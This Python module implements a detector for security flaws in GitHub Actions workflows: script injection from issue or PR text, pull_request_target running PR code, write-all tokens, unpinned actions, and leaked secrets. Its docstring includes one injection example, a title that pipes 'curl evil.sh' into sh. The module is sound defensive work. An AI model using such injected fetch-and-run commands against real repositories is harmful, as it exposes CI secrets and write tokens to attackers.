"""Rules for GitHub Actions workflows (#157). Works offline.

A workflow runs with the token and the secrets of the repository, and agents write them often.

- ZTG-GHA-001 Text that outsiders write (the title or body of an issue or pull request, a
  branch name, a comment, a commit message) put with `${{ }}` inside a `run:` script or the
  script of `actions/github-script`: GitHub pastes it into the script before running it, so
  a title such as `"; curl evil.sh | sh #` runs.
- ZTG-GHA-002 `pull_request_target` or `workflow_run` that checks out the code of the pull
  request: that code then runs with the secrets and the write token of the repository.
- ZTG-GHA-003 (medium) `permissions: write-all`.
- ZTG-GHA-004 A third-party action used from a branch (`someone/thing@main`): whoever can
  push to that branch changes the code that runs with the secrets.
- ZTG-GHA-005 (medium) A third-party action used from a tag, which can be moved, or from the
  release branch of one version (`release/v1`).
- ZTG-GHA-006 A secret printed in the log (`echo ${{ secrets.TOKEN }}`).
- ZTG-GHA-007 (medium) A secret put into a command line, where other programs of the machine
  and error messages can show it.

Actions of GitHub (`actions/`, `github/`), local ones (`./`) and Docker images are trusted.
The ideas come from public advice of GitHub ("Security hardening for GitHub Actions") and
from the list of audits of zizmor; no code was taken from it (see NOTICE).
"""

from __future__ import annotations

import re
from pathlib import Path

from zero_token_guard.detectors.base import Detector, SourceFile
from zero_token_guard.detectors.yaml_lines import Node, parse
from zero_token_guard.findings import Finding, Severity
from zero_token_guard.rules import Rule, register

DETECTOR_NAME = "workflows"
CHEAT_SHEET = "CI_CD_Security_Cheat_Sheet"


def _rule(rule_id, title, severity, cwe, owasp, fix_hint) -> Rule:
    return register(
        Rule(rule_id, title, severity, cwe, owasp, fix_hint, CHEAT_SHEET, DETECTOR_NAME)
    )


INJECTION_RULE = _rule(
    "ZTG-GHA-001",
    "Untrusted text in a workflow script",
    Severity.HIGH,
    "CWE-78",
    "A05",
    'pass the value through env: (TITLE: ${{ ... }}) and use "$TITLE" in the script',
)
PR_CODE_RULE = _rule(
    "ZTG-GHA-002",
    "Workflow runs the code of a pull request with secrets",
    Severity.HIGH,
    "CWE-829",
    "A08",
    "use the pull_request event to build and test the code of a pull request; keep "
    "pull_request_target for steps that do not check it out",
)
WRITE_ALL_RULE = _rule(
    "ZTG-GHA-003",
    "Workflow token with every permission",
    Severity.MEDIUM,
    "CWE-732",
    "A01",
    "give the token only what the job needs, such as permissions: { contents: read }",
)
BRANCH_ACTION_RULE = _rule(
    "ZTG-GHA-004",
    "Third-party action used from a branch",
    Severity.HIGH,
    "CWE-829",
    "A08",
    "pin the action to a full commit hash (owner/action@<40 hex> # v1.2.3)",
)
TAG_ACTION_RULE = _rule(
    "ZTG-GHA-005",
    "Third-party action used from a tag",
    Severity.MEDIUM,
    "CWE-829",
    "A08",
    "pin the action to a full commit hash (owner/action@<40 hex> # v1.2.3)",
)
PRINTED_SECRET_RULE = _rule(
    "ZTG-GHA-006",
    "Secret printed in a workflow log",
    Severity.HIGH,
    "CWE-532",
    "A09",
    "do not print secrets; pass them through env: to the command that needs them",
)
SECRET_ARGUMENT_RULE = _rule(
    "ZTG-GHA-007",
    "Secret on a command line of a workflow",
    Severity.MEDIUM,
    "CWE-214",
    "A02",
    "pass the secret through env: and let the program read it, or use --password-stdin",
)

#: Values of the event that anyone who opens an issue or a pull request chooses.
UNTRUSTED = re.compile(
    r"\$\{\{[^}]*?\b("
    r"github\.event\.(?:issue|pull_request|discussion)\.(?:title|body)"
    r"|github\.event\.(?:comment|review|review_comment)\.body"
    r"|github\.event\.pull_request\.head\.(?:ref|label|repo\.default_branch)"
    r"|github\.event\.(?:head_commit|commits(?:\[\d+\]|\.\*))\.(?:message|author\.(?:email|name))"
    r"|github\.event\.pages(?:\[\d+\]|\.\*)\.page_name"
    r"|github\.event\.workflow_run\.(?:head_branch|display_title|head_commit\.message)"
    r"|github\.head_ref"
    r")\b",
)
#: A reference to the code of the pull request (not of the base branch).
PR_HEAD = re.compile(
    r"github\.event\.pull_request\.head\.(?:sha|ref)|github\.head_ref|"
    r"github\.event\.pull_request\.merge_commit_sha|github\.event\.workflow_run\.head_(?:sha|branch)|"
    r"refs/pull/|github\.event\.number|github\.event\.pull_request\.number"
)
CHECKOUT_COMMAND = re.compile(r"\b(?:gh\s+pr\s+checkout|git\s+(?:checkout|fetch|switch|pull))\b")
SECRET = re.compile(r"\$\{\{\s*secrets\.([A-Za-z_][\w-]*)\s*\}\}")
PRINT = re.compile(
    r"^\s*(?:sudo\s+)?(?:echo|printf|print|cat|Write-Host|Write-Output|console\.log)\b",
    re.IGNORECASE,
)
#: Where a secret may go without being printed or put on a command line.
SAFE_SINK = re.compile(
    r"\|\s*\S|>>?\s*\S|\$GITHUB_(?:ENV|OUTPUT)|--password-stdin|::add-mask::"
    r"|[!=]=\s*(?:''|\"\")|\s-[zn]\s"  # only checks whether the secret is empty
)
FULL_HASH = re.compile(r"^[0-9a-f]{40}$")
#: `v1`, `v1.2.3`, `1.2`, `v2-beta`: a version, so a tag rather than a branch. A release
#: branch of one version (`release/v1`) moves like a tag of that version.
VERSION_TAG = re.compile(r"^(?:releases?/)?v?\d+(?:\.\d+)*(?:[-+.][\w.\-+]*)?$")
TRUSTED_OWNERS = frozenset({"actions", "github"})


def is_workflow(path: Path) -> bool:
    if path.suffix.casefold() not in {".yml", ".yaml"}:
        return False
    parts = [part.casefold() for part in path.parts]
    in_workflows = len(parts) >= 3 and parts[-3:-1] == [".github", "workflows"]
    return in_workflows or path.stem.casefold() == "action"


class WorkflowsDetector(Detector):
    """GitHub Actions workflows and composite actions."""

    name = DETECTOR_NAME

    def handles(self, path: Path) -> bool:
        return is_workflow(path)

    def scan(self, source: SourceFile) -> list[Finding]:
        root = parse(source.text)
        findings: list[Finding] = []
        seen: set[tuple[str, int]] = set()

        def add(rule: Rule, line: int, detail: str) -> None:
            if (rule.rule_id, line) not in seen:
                seen.add((rule.rule_id, line))
                findings.append(rule.finding(source.path, line, f"{rule.title}: {detail}"))

        runs_pr_events = _triggers(root) & {"pull_request_target", "workflow_run"}
        for node in root.walk():
            if node.key == "permissions" and node.text.strip().casefold() == "write-all":
                add(WRITE_ALL_RULE, node.line, "permissions: write-all")
        for step in _steps(root):
            uses = step.get("uses")
            run = step.get("run")
            if uses is not None:
                _check_action(uses, add)
            scripts = [] if run is None else [run]
            script = step.get("with").get("script") if step.get("with") else None
            if uses is not None and "github-script" in uses.text and script is not None:
                scripts.append(script)
            for block in scripts:
                for line, text in block.text_lines():
                    for match in UNTRUSTED.finditer(text):
                        add(INJECTION_RULE, line, f"{match.group(1)} in {block.key}")
                    if run is block:
                        _check_secrets(line, text, add)
                    if runs_pr_events and CHECKOUT_COMMAND.search(text) and PR_HEAD.search(text):
                        add(PR_CODE_RULE, line, f"{', '.join(sorted(runs_pr_events))} runs it")
            if runs_pr_events and uses is not None and "actions/checkout" in uses.text:
                options = step.get("with")
                for key in ("ref", "repository"):
                    value = options.get(key) if options is not None else None
                    if value is not None and (
                        PR_HEAD.search(value.text) or "head.repo.full_name" in value.text
                    ):
                        events = ", ".join(sorted(runs_pr_events))
                        add(PR_CODE_RULE, value.line, f"{events} checks out the pull request")
                        break
        findings.sort(key=lambda f: (f.line, f.rule_id))
        return findings


def _triggers(root: Node) -> set[str]:
    """The events in `on:` (a name, a list or a map)."""
    found: set[str] = set()
    for node in root.children:
        if node.key not in {"on", "true"}:  # YAML 1.1 reads a bare `on` as true
            continue
        if node.value and not node.children:
            found.add(node.text.strip())
        for child in node.children:
            found.add((child.key or child.text).strip())
    return found


def _steps(root: Node) -> list[Node]:
    """Every step: of each job of a workflow, or of a composite action."""
    found = []
    for node in root.walk():
        if node.key == "steps":
            found += node.items()
    return found


def _check_action(uses: Node, add) -> None:
    reference = uses.text.strip()
    if reference.startswith(("./", "docker://")) or "@" not in reference:
        return
    name, _, version = reference.rpartition("@")
    owner = name.split("/", 1)[0].casefold()
    if owner in TRUSTED_OWNERS or FULL_HASH.match(version) or "${{" in reference:
        return
    if VERSION_TAG.match(version):
        add(TAG_ACTION_RULE, uses.line, f"{reference} (tag {version})")
    else:
        add(BRANCH_ACTION_RULE, uses.line, f"{reference} (branch {version})")


def _check_secrets(line: int, text: str, add) -> None:
    secrets = SECRET.findall(text)
    if not secrets or "GITHUB_TOKEN" in secrets and len(set(secrets)) == 1:
        return
    names = ", ".join(sorted(set(secrets)))
    if SAFE_SINK.search(text[text.find("${{ secrets") :]) or SAFE_SINK.search(text):
        return
    if PRINT.match(text):
        add(PRINTED_SECRET_RULE, line, f"secrets.{names} is printed")
    else:
        add(SECRET_ARGUMENT_RULE, line, f"secrets.{names} in a command")
